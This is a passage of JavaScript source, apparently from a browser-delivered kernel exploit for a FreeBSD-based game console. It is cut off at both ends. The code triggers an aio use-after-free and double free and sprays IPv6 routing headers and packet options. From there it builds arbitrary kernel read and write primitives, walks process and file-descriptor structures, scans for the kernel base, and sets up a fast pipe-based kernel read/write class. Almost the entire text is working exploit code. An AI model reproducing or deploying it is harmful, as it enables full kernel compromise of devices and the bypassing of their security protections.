mark("STAGE-2-DONE", "reqs1/reqs2/aio_info/target_id in hand");
state("stage 3: crafting the aio queue entry...", "warn");
sc(SYS.evf_delete, evf);
mark("EVF-DELETED", hx(evf));
const NUM_BATCHES = 2;
const aioIds2 = alloc(AIO_MAX_NUM * NUM_BATCHES * 4);
buildReqs1(AIO_MAX_NUM, -1);
function sprayBatches() {
for (let b = 0; b < NUM_BATCHES; ++b)
sc(SYS.aio_submit_cmd, AIO_CMD_READ | AIO_CMD_MULTI,
reqs1.addr, AIO_MAX_NUM, AIO_PRIORITY_HIGH,
aioIds2.addr.add32(b * AIO_MAX_NUM * 4));
}
function processBatches(cancel, poll, del) {
const total = AIO_MAX_NUM * NUM_BATCHES;
for (let o = 0; o < total; o += AIO_MAX_NUM) {
const a = aioIds2.addr.add32(o * 4);
if (cancel) sc(SYS.aio_multi_cancel, a, AIO_MAX_NUM, outs.addr);
if (poll) sc(SYS.aio_multi_poll, a, AIO_MAX_NUM, outs.addr);
if (del) sc(SYS.aio_multi_delete, a, AIO_MAX_NUM, outs.addr);
}
}
let qLeaked = false;
for (let r = 0; r < EVF_ATTEMPTS && !qLeaked; ++r) {
sprayBatches();
const len = getRthdr(dirty, 0x800);
const cmd = leakRthdr.dv.getUint32(0, true);
if (len === 8 && cmd === AIO_CMD_READ) {
qLeaked = true;
processBatches(true, false, false);
mark("QUEUE-LEAKED", "aio queue entry over the rthdr after "
+ r + " round(s), len=" + len + " ar2_cmd=" + hx(cmd));
break;
}
processBatches(true, true, true);
}
if (!check("aio-queue-entry-leaked-rthdr", qLeaked,
qLeaked ? "" : EVF_ATTEMPTS + " rounds, rthdr never became "
+ "an aio_entry")) return false;
sprayRthdr.dv.setUint32(4, 5, true);
put(sprayRthdr.dv, AR2_INFO, reqs1Aligned);
put(sprayRthdr.dv, AR2_BATCH, reqs2Addr.add32(REQS3_OFF));
sprayRthdr.dv.setUint32(REQS3_OFF + AR3_NUM_REQS, 1, true);
sprayRthdr.dv.setUint32(REQS3_OFF + AR3_REQS_LEFT, 0, true);
sprayRthdr.dv.setUint32(REQS3_OFF + AR3_STATE, AIO_STATE_COMPLETE, true);
sprayRthdr.dv.setUint32(REQS3_OFF + AR3_DONE, 0, true);
sprayRthdr.dv.setUint32(REQS3_OFF + AR3_LOCK_FLAGS, 0x67b0000, true);
put(sprayRthdr.dv, REQS3_OFF + AR3_LOCK, new int64(1, 0));
mark("BATCH-CRAFTED", "ar2_info=" + reqs1Aligned
+ " ar2_batch=" + reqs2Addr.add32(REQS3_OFF)
+ " ar3_state=COMPLETE");
if (sc(SYS.close, dirty).i32 === -1) {
check("dirty-socket-closed", false, "fd " + dirty);
return false;
}
mark("DIRTY-CLOSED", "fd " + dirty + " released the aio_entry");
twinSocks.length = 0;
let reqId = 0, dirty2 = -1;
const total2 = AIO_MAX_NUM * NUM_BATCHES;
for (let r = 0; r < EVF_ATTEMPTS && dirty2 < 0; ++r) {
for (let i = 0; i < ipv6Socks.length; ++i) {
sc(SYS.setsockopt, ipv6Socks[i], IPPROTO_IPV6, IPV6_RTHDR,
sprayRthdr.addr, sprayRthdrLen);
}
for (let o = 0; o < total2 && dirty2 < 0; o += AIO_MAX_NUM) {
for (let z = 0; z < AIO_MAX_NUM; ++z)
outs.dv.setInt32(z * 4, -1, true);
sc(SYS.aio_multi_cancel, aioIds2.addr.add32(o * 4),
AIO_MAX_NUM, outs.addr);
let reqIdx = -1;
for (let z = 0; z < AIO_MAX_NUM; ++z)
if (outs.dv.getUint32(z * 4, true) === AIO_STATE_COMPLETE) {
reqIdx = z; break;
}
if (reqIdx < 0) continue;
const abs = o + reqIdx;
reqId = aioIds2.dv.getUint32(abs * 4, true);
sc(SYS.aio_multi_poll, aioIds2.addr.add32(abs * 4), 1, outs.addr);
aioIds2.dv.setUint32(abs * 4, 0, true);
for (let k = 0; k < ipv6Socks.length; ++k) {
if (getRthdr(ipv6Socks[k], 0x80) === -1) continue;
if (leakRthdr.dv.getUint8(REQS3_OFF + AR3_DONE) !== 0) {
dirty2 = ipv6Socks[k];
twinSocks.push(dirty2);
ipv6Socks.splice(k, 1);
for (let m = 0; m < ipv6Socks.length; ++m)
sc(SYS.setsockopt, ipv6Socks[m], IPPROTO_IPV6,
IPV6_RTHDR, 0, 0);
const ns = sc(SYS.socket, AF_INET6, SOCK_DGRAM, 0).i32;
if (ns !== -1) ipv6Socks.push(ns);
mark("BATCH-OVERWRITTEN", "req_id=" + hx(reqId)
+ " dirty_fd=" + dirty2 + " after " + r
+ " round(s)");
break;
}
}
}
}
if (!check("crafted-aio-queue-entry-installed", dirty2 >= 0,
dirty2 >= 0 ? "" : "never observed ar3_done being set"))
return false;
processBatches(false, true, true);
const targetIds = alloc(8);
targetIds.dv.setUint32(0, reqId, true);
targetIds.dv.setUint32(4, targetId, true);
sc(SYS.aio_multi_poll, targetIds.addr.add32(4), 1, outs.addr);
mark("TARGET-ARMED", "req_id=" + hx(reqId) + " target_id="
+ hx(targetId) + " -- both deletes now free the same 0x100 "
+ "allocation");
committed2 = true;
const tDel = Date.now();
sc(SYS.aio_multi_delete, targetIds.addr, 2, outs.addr);
const delMs = Date.now() - tDel;
const derr0 = outs.dv.getUint32(0, true);
const derr1 = outs.dv.getUint32(4, true);
if (delMs > 300)
mark("DELETE-SLOW", "aio_multi_delete of the target pair took "
+ delMs + " ms. Normal is under 100. The 0x100 chunk has "
+ "been free and unclaimed for that whole time, so the "
+ "reclaim below is likely to fail -- and if it does, "
+ "that is the reason, not the spray.");
let ptwins = null;
const tclass = alloc(4), tclassLen = alloc(4);
for (let r = 0; r < EVF_ATTEMPTS && !ptwins; ++r) {
for (let i = 0; i < ipv6Socks.length; ++i)
sc(SYS.setsockopt, ipv6Socks[i], IPPROTO_IPV6,
IPV6_2292PKTOPTIONS, 0, 0);
for (let i = 0; i < ipv6Socks.length; ++i) {
tclass.dv.setInt32(0, i, true);
sc(SYS.setsockopt, ipv6Socks[i], IPPROTO_IPV6,
IPV6_TCLASS, tclass.addr, 4);
}
for (let j = 0; j < ipv6Socks.length; ++j) {
tclassLen.dv.setInt32(0, 4, true);
if (sc(SYS.getsockopt, ipv6Socks[j], IPPROTO_IPV6,
IPV6_TCLASS, tclass.addr, tclassLen.addr).i32 === -1)
continue;
const idx = tclass.dv.getInt32(0, true);
if (idx === j || idx < 0 || idx >= ipv6Socks.length) continue;
if (ipv6Socks[idx] === ipv6Socks[j]) { dupSeen++; continue; }
ptwins = { round: r, a: ipv6Socks[j], b: ipv6Socks[idx] };
const hi2 = Math.max(j, idx), lo2 = Math.min(j, idx);
ipv6Socks.splice(hi2, 1);
ipv6Socks.splice(lo2, 1);
for (let m = 0; m < 2; ++m) {
const ns = sc(SYS.socket, AF_INET6, SOCK_DGRAM, 0).i32;
if (ns === -1) continue;
tclass.dv.setInt32(0, ipv6Socks.length, true);
sc(SYS.setsockopt, ns, IPPROTO_IPV6, IPV6_TCLASS,
tclass.addr, 4);
ipv6Socks.push(ns);
}
break;
}
}
mark("DELETE-ERRS", hx(derr0) + "," + hx(derr1)
+ "   (" + delMs + " ms)");
check("target-deletes-reported-success",
derr0 === 0 && derr1 === 0, hx(derr0) + "," + hx(derr1));
if (ptwins && ptwins.a === ptwins.b) {
mark("FALSE-TWINS", "both pktopts twins are fd " + ptwins.a
+ " -- that is one socket seen twice, not an aliased "
+ "allocation. refusing to build a read primitive on it.");
ptwins = null;
}
if (!check("0x100-chunk-reclaimed-pktopts", !!ptwins,
ptwins ? ("pktopts twins are fds " + ptwins.a + " and "
+ ptwins.b + " after " + ptwins.round + " round(s)")
: "no pktopts twins found -- the 0x100 chunk is "
+ "dangling, reboot now"))
return false;
pktoptsTwins.push(ptwins.a, ptwins.b);
mark("STAGE-3-DONE", "pktopts twins fds "
+ pktoptsTwins.join(" and ")
+ " alias one 0x100 allocation. make_karw is step 4i, and "
+ "it is the first point where any of this can be repaired.");
state("stage 4: kernel read...", "warn");
sprayRthdr.u8.fill(0);
const karwLen = buildRthdr(sprayRthdr, 0x100);
const pktinfoSelf = reqs1Aligned.add32(PKTOPTS_PKTINFO);
put(sprayRthdr.dv, PKTOPTS_PKTINFO, pktinfoSelf);
mark("KARW-SPRAY", "rthdr len 0x" + karwLen.toString(16)
+ ", ip6po_pktinfo -> itself at " + pktinfoSelf);
if (sc(SYS.close, pktoptsTwins[1]).i32 === -1) {
check("second-pktopts-twin-closed", false,
"fd " + pktoptsTwins[1]);
return false;
}
mark("PKTOPTS-TWIN-CLOSED", "fd " + pktoptsTwins[1]
+ " freed the pktopts; fd " + pktoptsTwins[0]
+ " still points at it");
const tcBuf = alloc(4), tcLen = alloc(4);
let karwSock = -1;
for (let r = 0; r < EVF_ATTEMPTS && karwSock < 0; ++r) {
for (let i = 0; i < ipv6Socks.length; ++i) {
sprayRthdr.dv.setUint32(PKTOPTS_TCLASS,
((i << 0x10) | KARW_MARKER) >>> 0, true);
sc(SYS.setsockopt, ipv6Socks[i], IPPROTO_IPV6,
IPV6_RTHDR, sprayRthdr.addr, karwLen);
}
tcLen.dv.setInt32(0, 4, true);
if (sc(SYS.getsockopt, pktoptsTwins[0], IPPROTO_IPV6,
IPV6_TCLASS, tcBuf.addr, tcLen.addr).i32 === -1)
continue;
const marker = tcBuf.dv.getUint32(0, true) >>> 0;
if ((marker & 0xffff) === KARW_MARKER) {
const which = marker >>> 0x10;
if (which < ipv6Socks.length) {
karwSock = ipv6Socks[which];
ipv6Socks.splice(which, 1);
mark("PKTOPTS-OVERWRITTEN", "fd " + karwSock
+ " now backs fd " + pktoptsTwins[0]
+ "'s pktopts, after " + r + " round(s)");
}
}
}
if (!check("rthdr-sprayed-live-pktopts",
karwSock >= 0,
karwSock >= 0 ? "" : "the 0x1337 marker never appeared "
+ "in IPV6_TCLASS")) return false;
pktoptsTwins[1] = karwSock;
const pktinfo = alloc(0x14), nhopLen = alloc(4), kbuf = alloc(0x20);
let kreadCalls = 0, kreadFail = 0;
let kwriteCalls = 0;
function pktinfoSet(fill) {
kwriteCalls++;
pktinfo.u8.fill(0);
fill(pktinfo.dv);
return sc(SYS.setsockopt, pktoptsTwins[0], IPPROTO_IPV6,
IPV6_PKTINFO, pktinfo.addr, 0x14).i32;
}
function pktinfoGet() {
pktinfo.u8.fill(0);
optLen.dv.setInt32(0, 0x14, true);
const r = sc(SYS.getsockopt, pktoptsTwins[0], IPPROTO_IPV6,
IPV6_PKTINFO, pktinfo.addr, optLen.addr).i32;
return r === 0 ? new int64(pktinfo.dv.getUint32(0, true),
pktinfo.dv.getUint32(4, true))
: null;
}
function kread8(addr) {
kreadCalls++;
let off = 0;
kbuf.u8.fill(0);
while (off < 8) {
pktinfo.u8.fill(0);
put(pktinfo.dv, 0, pktinfoSelf);
put(pktinfo.dv, 8, addr.add32(off));
if (sc(SYS.setsockopt, pktoptsTwins[0], IPPROTO_IPV6,
IPV6_PKTINFO, pktinfo.addr, 0x14).i32 === -1) {
kreadFail++; return null;
}
nhopLen.dv.setInt32(0, 8 - off, true);
if (sc(SYS.getsockopt, pktoptsTwins[0], IPPROTO_IPV6,
IPV6_NEXTHOP, kbuf.addr.add32(off),
nhopLen.addr).i32 === -1) {
kreadFail++; return null;
}
const n = nhopLen.dv.getInt32(0, true);
if (n === 0) { kbuf.dv.setUint8(off, 0); off += 1; }
else off += n;
}
return new int64(kbuf.dv.getUint32(0, true),
kbuf.dv.getUint32(4, true));
}
const cvWord = kread8(evfCv);
let kstr = "";
if (cvWord) {
for (let i = 0; i < 8; ++i) {
const c = kbuf.dv.getUint8(i);
if (c === 0) break;
kstr += String.fromCharCode(c);
}
}
mark("KREAD-EVF-CV", evfCv + " -> " + (cvWord || "FAILED")
+ "  as text: '" + kstr + "'");
if (!check("kernel-memory-reads-string-evf",
kstr === "evf cv", "got '" + kstr + "'")) return false;
const myPid = sc(SYS.getpid).i32;
let curproc = null, curprocFrom = "none";
if (kLeakFp) {
const pipeL = kread8(kLeakFp);
let cnt = null, sz = null, buf = null;
if (pipeL && kptr(pipeL)) {
cnt = kread8(pipeL);
sz = kread8(pipeL.add32(8));
buf = kread8(pipeL.add32(0x10));
}
const readEnd = !!buf && kptr(buf) && !!sz && sz.hi === 0x4000;
const writeEnd = !!buf && buf.low === 0 && buf.hi === 0
&& !!sz && sz.low === 0 && sz.hi === 0;
mark("SIGIO-PIPE", "ar2_file " + kLeakFp + " -> f_data "
+ (pipeL || "?") + "   pipebuf cnt|in=" + (cnt || "?")
+ " out|size=" + (sz || "?") + " buffer=" + (buf || "?")
+ "   looks like " + (readEnd ? "a read end"
: writeEnd ? "a write end (no buffer of its own, "
+ "which is what pipe_create(wpipe, 0) makes)"
: "neither"));
if (pipeL && kptr(pipeL)) {
const sigBefore = kread8(pipeL.add32(0xd0));
const pidBuf = alloc(4);
pidBuf.dv.setInt32(0, myPid, true);
const io = sc(SYS.ioctl, leakPipe[1], FIOSETOWN,
pidBuf.addr).i32;
const sigAfter = io === 0
? kread8(pipeL.add32(0xd0)) : null;
mark("SIGIO-WALK", "ioctl(FIOSETOWN)=" + io
+ "  pipe_sigio before=" + (sigBefore || "?")
+ " after=" + (sigAfter || "?"));
const appeared = !!sigBefore && sigBefore.low === 0
&& sigBefore.hi === 0 && !!sigAfter && kptr(sigAfter);
check("pipe_sigio-null-became-kernel-pointer"
+ "exactly when FIOSETOWN was called", appeared,
appeared ? "so ar2_file+0 is f_data and +0xd0 is "
+ "pipe_sigio, both confirmed by a transition "
+ "we caused"
: "no transition, so this walk is not trusted");
if (appeared) {
const cand = kread8(sigAfter);
const pid2 = (cand && kptr(cand))
? kread8(cand.add32(0xb0)) : null;
const ok = !!pid2 && pid2.low === myPid && pid2.hi === 0;
mark("SIGIO-PID", "sigio->proc=" + (cand || "?")
+ "  p_pid=" + (pid2 ? pid2.low : "?")
+ " getpid=" + myPid);
check("proc-sigio-names-proc", ok,
ok ? "p_pid matches getpid(), so this is curproc "
+ "-- with no aio_info anywhere in the path"
: "p_pid " + (pid2 ? pid2.low : "?")
+ " -- rejected");
if (ok) { curproc = cand; curprocFrom = "sigio"; }
}
}
}
let aioCurproc = null;
for (let t = 0; t < 5 && !(aioCurproc && kptr(aioCurproc)); ++t) {
aioCurproc = kread8(aioInfoAddr.add32(8));
if (aioCurproc && kptr(aioCurproc)) break;
preTs.u8.fill(0);
preTs.dv.setUint32(8, 2000000, true);
sc(SYS.nanosleep, preTs.addr, 0);
}
mark("KREAD-CURPROC", "aio_info+8 = "
+ (aioCurproc ? aioCurproc.toString() : "FAILED")
+ (aioCurproc && kptr(aioCurproc) ? "  (kernel pointer)"
: "  (NOT a kernel pointer -- ar2_info was reclaimed)"));
if (aioCurproc && kptr(aioCurproc) && !curproc) {
curproc = aioCurproc; curprocFrom = "aio_info";
}
if (curproc && aioCurproc && kptr(aioCurproc))
check("curproc-routes-agree",
sameI64(curproc, aioCurproc),
curprocFrom === "sigio"
? "sigio " + curproc + " vs aio_info " + aioCurproc
: "");
if (!(curproc && kptr(curproc))) {
mark("CURPROC-UNAVAILABLE", "neither route produced a proc. "
+ "ar2_file=" + (kLeakFp || "null") + ", aio_info at "
+ aioInfoAddr + " reads " + (aioCurproc || "null")
+ ". This gates the ofiles walk only; the kernel WRITE "
+ "below is unaffected.");
} else {
mark("CURPROC", curproc + " via " + curprocFrom);
}
const haveCurproc = !!(curproc && kptr(curproc));
if (haveCurproc) {
check("curproc-kernel-pointer", true, curproc.toString());
const pPid = kread8(curproc.add32(0xb0));
mark("KREAD-PID", "p_pid=" + (pPid ? pPid.low : "?")
+ " getpid=" + myPid);
check("pid-read-kernel-matches-getpid",
!!pPid && pPid.low === myPid && pPid.hi === 0,
(pPid ? pPid.low : "?") + " vs " + myPid);
const pFd = kread8(curproc.add32(0x48));
const fdtOfiles = pFd ? kread8(pFd) : null;
mark("KREAD-FDT", "p_fd=" + (pFd || "?")
+ " fdt_ofiles=" + (fdtOfiles || "?"));
check("file-descriptor-table-reachable",
!!fdtOfiles && kptr(fdtOfiles),
fdtOfiles ? fdtOfiles.toString() : "null");
if (kLeakFp && fdtOfiles && kptr(fdtOfiles)) {
const slot = kread8(fdtOfiles.add32(leakPipe[1] * 8));
const match = !!slot && sameI64(slot, kLeakFp);
mark("OFILES-CROSSCHECK", "ofiles[" + leakPipe[1] + "] = "
+ (slot || "?") + "   ar2_file said " + kLeakFp);
check("ofiles-table-contains-struct-file"
+ "stage 2 leaked", match,
match ? "so fdt_ofiles is correct and entries are 8 "
+ "bytes apart, not FreeBSD's 0x30"
: "the table, the stride, or curproc is wrong");
}
if (fdtOfiles && kptr(fdtOfiles) && pipesOk) {
const FILEDESCENT_SIZE = 8;
function pipeFData(fd) {
const fp = kread8(fdtOfiles.add32(fd * FILEDESCENT_SIZE));
if (!fp || !kptr(fp)) return null;
const d = kread8(fp);
return (d && kptr(d)) ? { fp: fp, data: d } : null;
}
const m = pipeFData(masterPipe[0]);
const sl = pipeFData(slavePipe[0]);
mark("PIPE-FILE", "master fd " + masterPipe[0] + " file="
+ (m ? m.fp : "?") + " f_data=" + (m ? m.data : "?"));
mark("PIPE-FILE", "slave  fd " + slavePipe[0] + " file="
+ (sl ? sl.fp : "?") + " f_data=" + (sl ? sl.data : "?"));
const both = !!m && !!sl && m.data.low !== sl.data.low;
if (both) {
pipeM = m.data; pipeS = sl.data;
pipeMFp = m.fp; pipeSFp = sl.fp;
kFdtOfiles = fdtOfiles;
}
check("pipes-struct-pipe-addresses-read",
both, both ? "" : "one of them did not resolve");
if (both) {
const pb = [];
for (let o = 0; o < 0x18; o += 8)
pb.push(kread8(m.data.add32(o)));
mark("PIPEBUF", "master pipebuf now: "
+ pb.map(function (x) { return x ? x.toString() : "?"; })
.join(" "));
}
} else if (!pipesOk) {
mark("PIPE-WALK-SKIPPED", "no pipe pairs to walk");
}
} else {
mark("FDT-WALK-SKIPPED", "no live curproc, so the ofiles "
+ "walk cannot run. That walk is only needed for the "
+ "PIPE route to fast R/W -- the write primitive below "
+ "comes out of ip6po_pktinfo and needs none of it.");
}
mark("KREAD-STATS", kreadCalls + " kread8 calls, "
+ kreadFail + " failed");
state("stage 5: kernel write...", "warn");
const kwTarget = pktinfoSelf.sub32(8);
const KW_A = 0x4b571337, KW_B = 0xfeedc0de;
const before = kread8(kwTarget);
mark("KWRITE-TARGET", kwTarget + " currently holds "
+ (before || "unreadable"));
const aimRc = pktinfoSet(function (dv) {
put(dv, 0, kwTarget);
put(dv, 8, new int64(0, 0));
});
const seen = pktinfoGet();
const aimOk = aimRc === 0 && seen !== null && before !== null
&& seen.low === before.low && seen.hi === before.hi;
mark("KWRITE-AIM", "ip6po_pktinfo -> " + kwTarget
+ " (setsockopt=" + aimRc + "); reading back through it "
+ "gives " + (seen || "null") + ", target held " + (before || "?"));
check("write-pointer-landed-where-aimed", aimOk,
aimOk ? "" : "getsockopt(IPV6_PKTINFO) does not match an "
+ "independent kread8 of the target -- NOT writing");
if (!aimOk) {
for (let r = 0; r < 8; ++r) {
put(sprayRthdr.dv, PKTOPTS_PKTINFO, pktinfoSelf);
for (let i = 0; i < ipv6Socks.length; ++i)
sc(SYS.setsockopt, ipv6Socks[i], IPPROTO_IPV6,
IPV6_RTHDR, sprayRthdr.addr, karwLen);
const c = kread8(evfCv);
if (c && kbuf.dv.getUint8(0) === 0x65) break;
}
mark("KWRITE-ABORTED", "aim=unconfirmed write=none "
+ "selfref=restored");
} else {
const wrc = pktinfoSet(function (dv) {
dv.setUint32(0, KW_A, true);
dv.setUint32(4, KW_B, true);
put(dv, 8, pktinfoSelf);
});
const back = kread8(kwTarget);
const wroteOk = wrc === 0 && back !== null
&& back.low === KW_A && back.hi === KW_B;
mark("KWRITE", "wrote " + hx(KW_B) + hx(KW_A).slice(2)
+ " at " + kwTarget + " (setsockopt=" + wrc
+ "), kread8 returns " + (back || "unreadable"));
check("arbitrary-kernel-address-took-20",
wroteOk, wroteOk ? "" : "read back " + (back || "null"));
const cvAgain = kread8(evfCv);
let kstr2 = "";
if (cvAgain) for (let i = 0; i < 8; ++i) {
const c = kbuf.dv.getUint8(i);
if (c === 0) break;
kstr2 += String.fromCharCode(c);
}
check("read-primitive-survives-write", kstr2 === "evf cv",
"'" + kstr2 + "' after " + kwriteCalls + " pktinfo writes");
check("ip6po_pktinfo-not-left-interior",
kstr2 === "evf cv",
"a dangling interior pointer here is a free() of a "
+ "non-allocation at teardown -- that is what panicked "
+ "the last run");
if (wroteOk && kstr2 === "evf cv")
mark("KERNEL-RW", "read=ok write=ok via=pktopts "
+ "aim=verified selfref=restored");
}
state("stage 6: locating the kernel base...", "warn");
const KSTR_RESIDUE = evfCv.low & 0x3fff;
const KSTR_LO = params.has("kstrlo")
? parseInt(params.get("kstrlo"), 16) : 0x780000;
const KSTR_HI = params.has("kstrhi")
? parseInt(params.get("kstrhi"), 16) : 0x800000;
const ELF_MAGIC = 0x464c457f;
mark("KSTR-PLAN", "residue=0x" + KSTR_RESIDUE.toString(16)
+ " window=0x" + KSTR_LO.toString(16) + "..0x"
+ KSTR_HI.toString(16) + " step=0x4000 order=ascending");
if (KSTR_RESIDUE !== 0x26f)
mark("KSTR-RESIDUE-ODD", "expected 0x26f from the earlier "
+ "runs but this one gives 0x" + KSTR_RESIDUE.toString(16)
+ " -- the constraint may not hold, treat the result "
+ "with suspicion");
let first = KSTR_LO;
while ((first & 0x3fff) !== KSTR_RESIDUE) first++;
let kstrOff = -1, kbase = null, tried = 0, lastRead = null;
for (let off = first; off <= KSTR_HI; off += 0x4000) {
const cand = evfCv.sub32(off);
const w = kread8(cand);
tried++;
lastRead = w;
if (!w) break;
if ((w.low >>> 0) === ELF_MAGIC) {
kstrOff = off; kbase = cand; break;
}
}
mark("KSTR-SCAN", tried + " candidate(s) tested, last read "
+ (lastRead || "null")
+ (kstrOff >= 0 ? "" : " -- no ELF header found"));
if (kstrOff >= 0) {
const hdr = kread8(kbase.add32(0x10));
const eType = hdr ? (hdr.low & 0xffff) : -1;
const eMachine = hdr ? ((hdr.low >>> 16) & 0xffff) : -1;
const ident = kread8(kbase);
const eiClass = ident ? (ident.hi & 0xff) : -1;
mark("KERNEL-BASE", kbase + "   e_type=" + eType
+ " e_machine=0x" + eMachine.toString(16)
+ " ei_class=" + eiClass);
const hdrOk = (eType === 2 || eType === 3) && eMachine === 0x3e
&& eiClass === 2;
check("elf-header-base-checks", hdrOk,
"want e_type 2 or 3, e_machine 0x3e, ei_class 2");
if (hdrOk) {
mark("OFF-KSTR", "0x" + kstrOff.toString(16)
+ "   (evf_cv " + evfCv + " - kernel base " + kbase
+ ")   residue 0x" + (kstrOff & 0x3fff).toString(16));
mark("OFF-KSTR-COMPARE", "known: 6.00 0x7da91c, 7.xx "
+ "0x7f92cb, 8.xx 0x79a92e, 9.xx 0x7edcff, PSFree "
+ "0x7f6f27 -- this one is 0x" + kstrOff.toString(16));
check("off_kstr for " + key + " recovered", true,
"0x" + kstrOff.toString(16)
+ (off.k_evf_cv !== undefined
? (kstrOff === off.k_evf_cv
? "   matches the table"
: "   TABLE SAYS 0x" + off.k_evf_cv.toString(16))
: "   (no table value to compare)"));
}
} else {
check("off_kstr for " + key + " recovered", false,
"no ELF header in the window -- either it is not mapped "
+ "or off_kstr is outside 0x" + KSTR_LO.toString(16)
+ "..0x" + KSTR_HI.toString(16)
+ ". Widen with ?kstrlo=&kstrhi= only after deciding "
+ "the overshoot is acceptable.");
}
if (pipeM && pipeS) {
let slowMs = 0, slowOk = 0;
{
const t0 = Date.now();
for (let i = 0; i < 32; ++i) if (kread8(evfCv)) slowOk++;
slowMs = Date.now() - t0;
}
const slowBps = Math.round(slowOk * 8 * 1000 / Math.max(1, slowMs));
mark("SLOW-READ-BENCH", slowOk + "/32 eight-byte reads via "
+ "setsockopt+getsockopt in " + slowMs + " ms = "
+ slowBps + " bytes/s");
let preflightOk = false;
{
const pat = alloc(0x18), got = alloc(0x18);
for (let i = 0; i < 0x18; ++i) pat.u8[i] = 0xa0 + i;
got.u8.fill(0);
const w = sc(SYS.write, masterPipe[1], pat.addr, 0x18).i32;
const midCnt = kread8(pipeM);
const r = sc(SYS.read, masterPipe[0], got.addr, 0x18).i32;
const endCnt = kread8(pipeM);
const endOut = kread8(pipeM.add32(8));
let same = w === 0x18 && r === 0x18;
for (let i = 0; same && i < 0x18; ++i)
same = got.u8[i] === pat.u8[i];
const reset = !!endCnt && endCnt.low === 0 && endCnt.hi === 0
&& !!endOut && endOut.low === 0;
mark("PIPE-PREFLIGHT", "write=" + w + " read=" + r
+ "  bytes identical=" + same
+ "  pipebuf mid cnt|in=" + (midCnt || "?")
+ "  end cnt|in=" + (endCnt || "?")
+ "  end out|size=" + (endOut || "?"));
preflightOk = same && reset;
check("0x18-write-read-round-trips-master"
+ "and leaves cnt/in/out at zero", preflightOk,
preflightOk ? "so flush() is repeatable"
: "flush() would walk forward through the buffer "
+ "-- refusing to aim the pipebuf");
}
if (preflightOk) try {
const PIPEBUF_OUT = 8;
const PIPE_PAGE = 0x4000;
const PIPEBUF_SIZEOF = 0x18;
const outAddr = pipeM.add32(PIPEBUF_OUT);
const beforeOut = kread8(outAddr);
const aimRc = pktinfoSet(function (dv) {
put(dv, 0, outAddr);
put(dv, 8, new int64(0, 0));
});
const seenOut = pktinfoGet();
const aimOk = aimRc === 0 && seenOut && beforeOut
&& seenOut.low === beforeOut.low
&& seenOut.hi === beforeOut.hi;
mark("FASTRW-AIM", "ip6po_pktinfo -> " + outAddr
+ "; through it reads " + (seenOut || "null")
+ ", kread8 said " + (beforeOut || "?"));
check("pipebuf-aim-confirmed-before-writing",
aimOk, aimOk ? "" : "NOT writing");
if (aimOk) {
const wRc = pktinfoSet(function (dv) {
dv.setUint32(0, 0, true);
dv.setUint32(4, PIPE_PAGE, true);
put(dv, 8, pipeS);
});
mark("FASTRW-WRITE", "master pipebuf <- out=0 size=0x"
+ PIPE_PAGE.toString(16) + " buffer=" + pipeS
+ " (setsockopt=" + wRc + ")");
pktinfo.u8.fill(0);
optLen.dv.setInt32(0, 0x14, true);
sc(SYS.getsockopt, pktoptsTwins[0], IPPROTO_IPV6,
IPV6_PKTINFO, pktinfo.addr, optLen.addr);
const gotSize = pktinfo.dv.getUint32(4, true);
const gotBuf = new int64(pktinfo.dv.getUint32(8, true),
pktinfo.dv.getUint32(12, true));
mark("FASTRW-READBACK", "pipebuf out="
+ pktinfo.dv.getUint32(0, true) + " size=0x"
+ gotSize.toString(16) + " buffer=" + gotBuf
+ "   want buffer=" + pipeS);
const shaped = gotSize === PIPE_PAGE
&& gotBuf.low === pipeS.low && gotBuf.hi === pipeS.hi;
check("master-pipe-buffer-points-slave",
shaped, "");
if (shaped) {
for (let i = openFds.length - 1; i >= 0; --i)
if (openFds[i] === masterPipe[0]
|| openFds[i] === masterPipe[1]
|| openFds[i] === slavePipe[0]
|| openFds[i] === slavePipe[1])
openFds.splice(i, 1);
mark("PIPES-PINNED", "master " + masterPipe
+ " and slave " + slavePipe + " taken off "
+ "the cleanup list -- closing master would "
+ "kmem_free slave's struct pipe");
state("building KernelView...", "warn");
function toI64(v) {
return (typeof v === "number")
? new int64(v >>> 0, v < 0 ? 0xffffffff : 0)
: v;
}
class KernelView {
constructor(masterPipeFds, slavePipeFds) {
if (!Array.isArray(masterPipeFds)
|| masterPipeFds.length !== 2)
throw new Error("pipe should have 2 fds for r/w");
if (!Array.isArray(slavePipeFds)
|| slavePipeFds.length !== 2)
throw new Error("pipe should have 2 fds for r/w");
this.view = alloc(8);
this.masterPipe = masterPipeFds.slice();
this.slavePipe = slavePipeFds.slice();
const fds = [this.masterPipe[0], this.masterPipe[1],
this.slavePipe[0], this.slavePipe[1]];
for (let i = 0; i < fds.length; ++i)
if (sc(SYS.fcntl, fds[i], F_SETFL,
O_NONBLOCK).i32 === -1)
throw new Error("Unable to fcntl fd " + fds[i]);
this.pipeBuf = alloc(PIPEBUF_SIZEOF);
this.pipeBuf.u8.fill(0);
this.pipeBuf.dv.setUint32(0x0c, PIPE_PAGE, true);
this.flushes = 0;
this.bytesRead = 0;
this.bytesWritten = 0;
}
free() {  }
get dvBacking() { return this.view.addr; }
get pipeBacking() {
return new int64(this.pipeBuf.dv.getUint32(0x10, true),
this.pipeBuf.dv.getUint32(0x14, true));
}
set pipeBacking(addr) {
if (addr.low === 0 && addr.hi === 0)
throw new Error("Empty addr !!");
put(this.pipeBuf.dv, 0x10, addr);
}
get pipeCount() {
return this.pipeBuf.dv.getUint32(0, true);
}
set pipeCount(count) {
if (count < 0 || count > 0xffffffff)
throw new RangeError("count " + count
+ " out of range !!");
this.pipeBuf.dv.setUint32(0, count >>> 0, true);
}
flush() {
this.flushes++;
if (sc(SYS.write, this.masterPipe[1],
this.pipeBuf.addr, PIPEBUF_SIZEOF).i32 === -1)
throw new Error("Unable to write to fd "
+ this.masterPipe[1] + " !!");
if (sc(SYS.read, this.masterPipe[0],
this.pipeBuf.addr, PIPEBUF_SIZEOF).i32 === -1)
throw new Error("Unable to read from fd "
+ this.masterPipe[0] + " !!");
}
kread(dst, src, size) {
this.pipeBacking = src;
this.pipeCount = size;
this.flush();
const n = sc(SYS.read, this.slavePipe[0],
dst, size).i32;
if (n === -1)
throw new Error("Unable to read from fd "
+ this.slavePipe[0] + " !!");
this.bytesRead += n;
return n;
}
kwrite(dst, src, size) {
this.pipeBacking = dst;
this.pipeCount = size;
this.flush();
const n = sc(SYS.write, this.slavePipe[1],
src, size).i32;
if (n === -1)
throw new Error("Unable to write to fd "
+ this.slavePipe[1] + " !!");
this.bytesWritten += n;
return n;
}
getFloat32(byteOffset, littleEndian = false) {
this.view.u8.fill(0);
this.kread(this.dvBacking,
